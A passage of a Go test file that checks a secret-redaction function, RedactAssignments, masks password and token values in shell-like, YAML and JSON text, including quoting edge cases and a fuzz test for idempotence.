		In:         `note: it"s here & password: "hunter2`,
		WantResult: `note: it"s here & password: X`, WantValue: `"hunter2`,
	}, { // Test 3: A quote open before a value is still open after it.
		In:         `sh -c "user=a; password=hunter2"`,
		WantResult: `sh -c "user=a; password=X"`, WantValue: "hunter2",
	}, { // Test 4: A quote open before a value that continues onto the next line is still open after it.
		In:         "sh -c \"cmd=x\\\ny; password=hunter2\"",
		WantResult: "sh -c \"cmd=x\\\ny; password=X\"", WantValue: "hunter2",
	}, { // Test 5: The stray quote sits in a name: value and the secret in a name=value.
		In: `pass:0"&pass="hunter2`, WantResult: `pass:X&pass=X`, WantValue: `"hunter2`,
	}, { // Test 6: The stray quote sits in a name=value value and the secret in a name: value.
		In: `note=it"s & password: "hunter2`, WantResult: `note=it"s & password: "X`, WantValue: "hunter2",
	}, { // Test 7: A non-secret name: value ahead of a name=value secret on one line.
		In:         `note: it"s here & password="hunter2"`,
		WantResult: `note: it"s here & password=X`, WantValue: "hunter2",
	}, { // Test 8: Text joined onto the quote that closes the string is the value.
		In: `echo "a password="hunter2`, WantResult: `echo "a password="X`, WantValue: "hunter2",
	}, { // Test 9: A quote that closes the string before a space assigns nothing.
		In: `psql "password=" -c x`, WantResult: `psql "password=" -c x`,
	}, { // Test 10: A quote that closes the string before a separator assigns nothing.
		In: `sh -c "token=" && x`, WantResult: `sh -c "token=" && x`,
	}, { // Test 11: A quote the line's count left open, which the value's own quotes show was an
		// apostrophe, keeps the wide reading so redacting again reads the mask the same way.
		In: `it's password: 'x y' --all`, WantResult: `it's password: X`, WantValue: "x y",
	}, { // Test 12: The fuzz crash, an apostrophe that never closes inside a word, then a quoted
		// run whose assignment ends at the run's closing quote, so nothing is assigned.
		In: `!0:'"pAss:" "`, WantResult: `!0:'"pAss:" "`,
	}, { // Test 13: The fuzz crash, a YAML value that is a quoted scalar with text joined on, whose
		// closing quote the nested value starts at, keeps that quote after the mask.
		In: `0:"pAss:""0&"pAss :"0`, WantResult: `0:"pAss:X"&"pAss :"X`, WantValue: "0",
	}, { // Test 14: The same with a single-quoted scalar, whose doubled quote the value starts at.
		In: `0:'pAss:''x'y&'k'`, WantResult: `0:'pAss:X'&'k'`, WantValue: "x'y",
	}, { // Test 15: A scalar with a quoted run joined on is not one quote pair, and the scalar's own
		// closing quote is written back after the mask.
		In: `0:'pAss:'0'`, WantResult: `0:'pAss:X'`, WantValue: "0",
	}, { // Test 16: The fuzz crash, a scalar with text joined on whose masked form opened and ended
		// with a quote, so a second pass peeled two scalars as one pair.
		In: `0:"pAss:0"0:"pAss:""0`, WantResult: `0:"pAss:X"`, WantValue: "0",
	}, { // Test 17: The same with single quotes.
		In: `0:'pAss:0''pAss:'0'0`, WantResult: `0:'pAss:X'`, WantValue: "0",
	}, { // Test 18: Two quoted strings on one line are two strings, and the text between them stays.
		In:         `note: "password: hunter2" and "user: bob"`,
		WantResult: `note: "password: X" and "user: bob"`, WantValue: "hunter2",
	}}
	for testNum, test := range tests {
		t.Run(fmt.Sprintf("test %d", testNum), func(t *testing.T) {
			t.Parallel()
			got, found := RedactAssignments(test.In, "X")
			if diff := cmp.Diff(test.WantResult, got); diff != "" {
				t.Errorf("RedactAssignments(%q) mismatch (-want +got):\n%s", test.In, diff)
			}
			if twice, _ := RedactAssignments(got, "X"); twice != got {
				t.Errorf("redacting %q again gave %q", got, twice)
			}
			var values []string
			for _, a := range found {
				values = append(values, a.Value)
			}
			if test.WantValue == "" {
				if len(values) != 0 {
					t.Errorf("found values %q, want none", values)
				}
				return
			}
			if !slices.Contains(values, test.WantValue) {
				t.Errorf("found values %q, want %q among them", values, test.WantValue)
			}
		})
	}
}

// TestRedactAssignmentsMasksTextJoinedAfterTheQuote pins that text a shell joins onto the quoted
// string holding a secret is masked with it. The shell hands echo "password:hun"ter2 one word, and
// the value once ended at the quote, which left the end of the password in the clear.
func TestRedactAssignmentsMasksTextJoinedAfterTheQuote(t *testing.T) {
	t.Parallel()
	tests := []struct {
		In         string
		WantResult string
		WantValues []string
	}{{ // Test 0: Plain text joined on.
		In: `echo "password:hun"ter2 --all`, WantResult: `echo "password:X" --all`,
		WantValues: []string{"hun", "hunter2"},
	}, { // Test 1: The name=value form.
		In: `deploy -e "password=hun"ter2`, WantResult: `deploy -e "password=X"`,
		WantValues: []string{"hun", "hunter2"},
	}, { // Test 2: A second quoted run joined on, holding a space.
		In: `deploy -e 'token=hun'"ter 2" x`, WantResult: `deploy -e 'token=X' x`,
		WantValues: []string{"hun", "hunter 2"},
	}, { // Test 3: The string is itself the value of a name that is not secret.
		In: `note: "password:hun"ter2`, WantResult: `note: "password:X"`,
		WantValues: []string{"hun", "hunter2"},
	}, { // Test 4: A space after the quote joins nothing.
		In: `echo "password:hunter2" ok`, WantResult: `echo "password:X" ok`,
		WantValues: []string{"hunter2"},
	}, { // Test 5: A separator after the quote joins nothing.
		In: `echo "password:hunter2"; ls`, WantResult: `echo "password:X"; ls`,
		WantValues: []string{"hunter2"},
	}, { // Test 6: A comma after the quote goes on to the next JSON token.
		In: `["password:hunter2","user"`, WantResult: `["password:X","user"`,
		WantValues: []string{"hunter2"},
	}, { // Test 7: A name that is not secret keeps the text joined onto its value.
		In: `echo "user:bo"b`, WantResult: `echo "user:bo"b`,
	}, { // Test 8: A secret after the joined text is still found.
		In: `x "password:hun"ter2 "token:abc"`, WantResult: `x "password:X" "token:X"`,
		WantValues: []string{"hun", "hunter2", "abc"},
	}}
	for testNum, test := range tests {
		t.Run(fmt.Sprintf("test %d", testNum), func(t *testing.T) {
			t.Parallel()
			got, found := RedactAssignments(test.In, "X")
			if diff := cmp.Diff(test.WantResult, got); diff != "" {
				t.Errorf("RedactAssignments(%q) mismatch (-want +got):\n%s", test.In, diff)
			}
			if twice, _ := RedactAssignments(got, "X"); twice != got {
				t.Errorf("redacting %q again gave %q", got, twice)
			}
			var values []string
			for _, a := range found {
				values = append(values, a.Value)
			}
			if diff := cmp.Diff(test.WantValues, values, cmpopts.EquateEmpty()); diff != "" {
				t.Errorf("found values mismatch (-want +got):\n%s", diff)
			}
		})
	}
}

// FuzzRedactAssignmentsIsIdempotent searches for text whose redaction changes when it is redacted
// again, seeded with shapes that once did.
func FuzzRedactAssignmentsIsIdempotent(f *testing.F) {
	for _, seed := range []string{`password=''x`, `pass:'' b@`, `token="a"b`, `{"password":"x","u":"y"}`,
		"key: |\n  a\nnext: 1", `sh -c "password=a\"b c"`, `password: "abc" # note`,
		`pAss:0"&pAss:"`, `pAss:0"&pAss="`,
		`!0:'"pAss:" "`, `!0:"'"pAss:"" "`, `!0:"pAss:""" 0"`, "0=\"\npAss:\"0 0",
		`!0:"0:"'"pAss:" "`, `0:"pAss:""0&"pAss :"0`, `0:'pAss:''x'y&'k'`, `0:'pAss:'0'`,
		`0:"pAss:0"0:"pAss:""0`, `0:'pAss:0''pAss:'0'0`, `echo "pAss:a"b`} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, in string) {
		once, _ := RedactAssignments(in, "«redacted»")
		if twice, _ := RedactAssignments(once, "«redacted»"); twice != once {
			t.Errorf("redacting %q gave %q, and redacting that gave %q", in, once, twice)
		}
	})
}
